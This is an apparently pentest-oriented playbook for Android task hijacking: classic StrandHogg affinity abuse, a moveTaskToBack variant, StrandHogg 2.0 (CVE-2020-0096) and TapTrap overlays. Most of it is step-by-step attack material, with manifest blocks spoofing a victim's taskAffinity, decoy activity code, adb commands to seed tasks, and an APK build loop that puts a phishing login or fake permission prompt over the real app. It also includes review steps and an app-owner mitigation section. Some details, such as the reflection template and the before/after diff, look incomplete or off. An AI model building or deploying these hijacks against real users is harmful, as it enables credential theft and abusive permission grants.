# Android Task Hijacking — Field Playbook

## Task, Back Stack, Foreground Activity (operational model)

- **Task** = ordered back stack of activities; only the top activity is on screen (foreground).
- Launch A → B → C pushes A, B down the stack; finishing C resumes B.
- **Precondition for all techniques below:** the target must be launchable by the user from the launcher/home screen (or any external entry point) and the device must be on an affected OS build.

| Android version | Shared-affinity hijack (classic + default affinity) | StrandHogg 2.0 (CVE-2020-0096) |
|---|---|---|
| 7.x and earlier | Vulnerable if `taskAffinity` unset/package-named | Vulnerable |
| 8.0 / 8.1 / 9 | Vulnerable | Vulnerable only before May 2020 SPL; patched after |
| 10 | Vulnerable | Not affected |
| 11 (API 30) | Mitigated by default (tasks not shared across packages unless same UID) | Not affected |
| 12–14+ (API 31+) | Mitigated | Not affected |

---

## Classic "singleTask / StrandHogg" affinity hijack

**When to use:** target app leaves `android:taskAffinity` at its default (package name) or an explicit value; device runs Android 10 or older (or a build without the API 30 behavior change). Goal: show a phishing UI instead of the real app when the victim launches it.

1. Confirm the target's affinity is not unique (see *Static review* below). Record the exact victim package name, e.g. `com.victim.app`.
2. Build an attacker APK whose activity claims the victim's affinity and uses `singleTask`:

```xml
<activity
    android:name=".HackActivity"
    android:exported="true"
    android:launchMode="singleTask"
    android:taskAffinity="com.victim.app" />
```

3. Add a launcher entry point so the malicious app can be opened once (this seeds the task in Recents):

```xml
<activity
    android:name=".LauncherActivity"
    android:exported="true">
    <intent-filter>
        <action android:name="android.intent.action.MAIN" />
        <category android:name="android.intent.category.LAUNCHER" />
    </intent-filter>
</activity>
```

4. Implement the phishing/permission UI in `HackActivity` (WebView clone of the victim login, fake permission prompt, etc.).
5. Sign, install, and launch the attacker app once; confirm the seeded task exists:

```bash
adb install -r attacker.apk
adb shell monkey -p com.attacker.app -c android.intent.category.LAUNCHER 1
adb shell dumpsys activity activities | grep -i "com.victim.app"
```

6. Have the victim launch the real app (or trigger it yourself over a test device). Android finds the pre-existing task whose root affinity matches the victim package and brings it to the front — the attacker UI appears first.

---

## Default-affinity variant (moveTaskToBack) — "caller ID" pattern

**When to use:** victim app uses the standard launch mode and cannot be forced into `singleTask`; the attack relies only on affinity matching, so it works without any victim-side launch-mode cooperation. Requires Android 10 or older (Android 11 blocks cross-package task sharing by default).

1. Confirm the victim's root affinity equals its package name (default behavior when `android:taskAffinity` is never set).
2. Implement the decoy activity that hides its own task but stays in Recents:

```kotlin
class HackActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        moveTaskToBack(true) // keep the task in recents but out of sight
    }
}
```

3. Manifest only needs the victim package copied into `taskAffinity` (no special launch mode):

```xml
<activity
    android:name=".HackActivity"
    android:exported="true"
    android:taskAffinity="com.victim.app" />
```

Optionally keep the decoy out of Recents visibility for stealth:

```xml
<activity
    android:name=".HiddenActivity"
    android:excludeFromRecents="true"
    android:taskAffinity="com.victim.app" />
```

4. Install and open the malicious app once so a task with the victim's affinity exists in the background.
5. Launch the real app; the system re-uses the seeded task and brings the attacker activity to the foreground → phishing window or abusive permission request.

---

## StrandHogg 2.0 (CVE-2020-0096) — reflection-based task re-parenting

**When to use:** Android 8.0/8.1/9 device that has **not** received the May 2020 security patch level. The victim's `taskAffinity` may be perfectly configured — the exploit bypasses affinity entirely and the Android 11 cross-package restriction. Goal: inject the attacker's activity at the top of *every* running task.

1. Check the patch level; if it is 2020-05 or later, the device is patched and this technique does not apply:

```bash
adb shell getprop ro.build.version.security_patch
adb shell getprop ro.build.version.release
```

2. Install a zero-permission malicious app and open it once (single request).
3. From the app, enumerate running tasks and re-parent the attacker activity into each of them via reflection on hidden APIs:

```java
ActivityManager am = (ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
List<ActivityManager.RunningTaskInfo> tasks = am.getRunningTasks(50);
```

```java
// Template — the hidden API surface differs per OEM build; confirm method
// names/signatures against the target ROM before use.
Class<?> atm = Class.forName("android.app.ActivityTaskManager");
Method start = atm.getMethod("startActivity",
        Context.class, IBinder.class, String.class, int.class,
        Intent.class, String.class, int.class);
```

4. Because the activity is inserted at runtime, neither `launchMode` inspection nor static manifest analysis predicts the attack — only dynamic checks reveal it.
5. Confirm the injection by listing the tasks and comparing each task's root affinity with the activity package that owns its top activity:

```bash
adb shell dumpsys activity activities | grep -E "TASK|Root|affinity|AutoTask"
```

6. Legacy-device mitigation for the app owner: classic affinity hardening **plus** run-time self-verification (e.g. `ActivityManager#getRunningTasks` and validate that the top activity's package equals your own).

---

## Static review of the target manifest

**When to use:** during assessment, before building any exploit, to learn the exact affinity to target.

1. Extract the APK and pull `AndroidManifest.xml` (binary XML):

```bash
apktool d target.apk -o target_unpacked
```

2. Print the manifest and filter for affinity declarations:

```bash
# Using apkanalyzer (Android SDK)
apkanalyzer manifest print target.apk | grep -i taskaffinity

# Using AXMLPrinter2
java -jar AXMLPrinter2.jar AndroidManifest.xml | grep taskAffinity
```

3. Interpret the result:

| Manifest state | Verdict |
|---|---|
| No `taskAffinity` on any activity | Default = package name → hijackable on Android 10 and older |
| `android:taskAffinity=""` (empty) | Not hijackable via affinity matching |
| Custom affinity (unique per activity) | Not hijackable via affinity matching |
| Per-activity values, at least one non-empty | Enumerate each non-empty value; each is a candidate to spoof |

4. Also record `android:launchMode` (`singleTask`/`singleInstance`) and `android:exported` for each activity — needed to judge StrandHogg 2.0 impact and reachability.

---

## Dynamic review on the device

**When to use:** device is in scope, to prove a task-hijack condition end-to-end.

1. Open the target app and enumerate tasks:

```bash
adb shell dumpsys activity activities | grep -A3 "TASK" | grep -E "Root|affinity"
```

2. Flag any task whose root affinity matches the victim package while its top activity belongs to a different package.
3. Re-run with the app in the foreground and after rotating/relaunching; check the stack ordering:

```bash
adb shell dumpsys activity recents | grep -E "Recent #|realActivity|affinity"
adb shell dumpsys activity top | head -50
```

---

## Exploitation with Drozer

**When to use:** you already have a foothold (installed agent) and want to drive activity launches or enumerate exported components without building an APK.

1. Connect to the agent and start the session:

```bash
drozer console connect
```

2. Launch the target's main activity and dump its activity metadata:

```
run app.activity.start --component com.victim/.MainActivity --action android.intent.action.MAIN
run app.activity.info com.victim
```

3. Confirm the task now contains the target's own activity (no hijack yet — this is the clean baseline).

---

## Proof-of-concept build & install loop

**When to use:** producing a working attacker APK for a real device or emulator.

1. Scaffold a minimal project (Kotlin, `AppCompatActivity`), set `minSdk` low enough for the target device (e.g. 21) so one APK covers old and new targets.
2. Set `applicationId` to any name that is **not** the victim package (the affinity is what matters).
3. Paste the manifest block from the relevant technique section and implement the activity code.
4. Build and install:

```bash
./gradlew assembleDebug
adb install -r app/build/outputs/apk/debug/app-debug.apk
```

5. Seed the task, then launch the victim and screenshot the result:

```bash
adb shell monkey -p com.attacker.app -c android.intent.category.LAUNCHER 1
adb shell monkey -p com.victim.app -c android.intent.category.LAUNCHER 1
adb exec-out screencap -p > hijack.png
```

---

## Verifying the outcome

**When to use:** documenting the finding with evidence.

1. Capture the task list showing the attacker activity on top of the victim's task:

```bash
adb shell dumpsys activity activities > tasks_before.txt
adb shell dumpsys activity activities > tasks_after.txt
diff tasks_before.txt tasks_after.txt
```

2. Capture the screenshot and the `dumpsys` excerpt; the report needs: victim package, victim affinity, device Android version + patch level, attacker manifest block, and the reproduced foreground activity.

---

## App-owner mitigations (write-up remediation section)

**When to use:** producing remediation guidance for the client.

1. Set `android:taskAffinity=""` at the `<application>` level, or assign each activity a unique private affinity.
2. For sensitive screens, add `android:launchMode="singleInstance"` and verify the resulting task is not re-claimable.
3. Raise `targetSdkVersion` so Android 11+ behavior (no cross-package task sharing) applies.
4. Target Android 12 (API 31) or higher so the mandatory `android:exported` attribute forces an audit of every externally reachable component.
5. Add run-time self-defense: periodically query `ActivityTaskManager` / `getRunningTasks` and verify the top activity's package matches your own.
6. Verify the fix on an Android 10 device (still exposed) and an Android 11+ device.

---

## Adjacent surface: TapTrap / overlay tapjacking (2025)

**When to use:** task hijacking is not reachable (target hardened, device patched) but the goal is a phishing click or a dangerous-permission grant.

1. Check whether the target accepts overlay-based deception on Android 12–14: fully transparent, animation-driven activities can bypass overlay-touch restrictions.
2. Test with a transparent activity whose alpha animates while it overlays the victim screen, positioned so the system-deny dialog's tap target is displaced.
3. Assess both surfaces together; the end goal (phishing click / permission grant) is identical to task hijacking, so report them as one attack-surface pair.

---

## Precondition summary for a field engagement

| Requirement | Classic affinity | Default affinity | StrandHogg 2.0 |
|---|---|---|---|
| Victim affinity unset or package-named | Required | Required | Not required |
| Victim standard launch mode | Works | Required | Works |
| Device Android ≤ 10 | Required | Required | 8.0/8.1/9 only |
| May 2020 SPL applied | n/a | n/a | Blocks the attack |
| Device Android 11+ | n/a | n/a | n/a |

- Attacker needs only install + one launch of the malicious app; no permissions for the affinity variants.
- StrandHogg 2.0 requires no special permission either, but requires a pre-patch 8.0–9 ROM.
